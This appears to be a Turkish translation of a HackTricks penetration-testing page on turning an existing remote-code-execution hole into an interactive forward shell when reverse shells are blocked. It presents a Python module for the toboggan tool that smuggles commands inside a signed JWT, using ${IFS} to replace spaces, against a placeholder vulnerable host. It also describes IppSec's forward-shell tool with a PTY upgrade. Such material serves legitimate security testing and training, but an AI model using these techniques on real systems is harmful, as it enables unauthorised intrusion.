# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Mevcut Bir RCE Kanalı Üzerinden İleri Yönlü Shell

{{#include ../banners/hacktricks-training.md}}


RCE kullanılabilir olduğunda ancak ters yönlü bir shell güvenlik duvarı, NAT veya giden trafik filtrelemesi tarafından engellendiğinde, RCE kanalı üzerinden ileri yönlü bir shell yarı etkileşimli bir oturum sağlayabilir.<sup>[[1]](#references)</sup>

Bu amaç için önerilen araç, bir komut yürütme ilkelini etkileşimli bir oturuma saran [toboggan](https://github.com/n3rada/toboggan.git)’dır.<sup>[[1]](#references)</sup>

toboggan’ı kullanmak için hedef sisteminizin RCE bağlamına uygun bir Python modülü oluşturun; modülün arayüzü, komut çıktısını döndüren bir `execute(command, timeout)` işlevi bekler.<sup>[[1]](#references)</sup> Örneğin, `nix.py` adlı bir modül şu şekilde yapılandırılabilir:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Modülü toboggan’ın mevcut komut satırı biçimiyle çalıştırın:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Bu, etkileşimli oturumu başlatır. Yerleşik Burp Suite arka ucu için `toboggan --request burp_request.xml` kullanın; komut sarmalayıcı arka ucu için `toboggan --exec-wrapper '<command_template>'` kullanın.<sup>[[1]](#references)</sup>

Bir diğer seçenek de `IppSec` ileri yönlü shell uygulamasıdır: [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Aşağıdaki bölümleri değiştirmeniz gerekir:<sup>[[2]](#references)</sup>

- Güvenlik açığı bulunan ana makinenin URL'si
- Yükünüzün öneki ve son eki (varsa)
- Yükün gönderilme şekli (üstbilgiler? veriler? ek bilgiler?)

Ardından **komut gönderebilir** veya tam bir PTY elde etmek için **`upgrade` komutunu** kullanabilirsiniz; uygulama çıktıyı yaklaşık 1,3 saniyelik aralıklarla yoklar.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [kızak](https://github.com/n3rada/toboggan)
- [2] [ileri kabuk](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
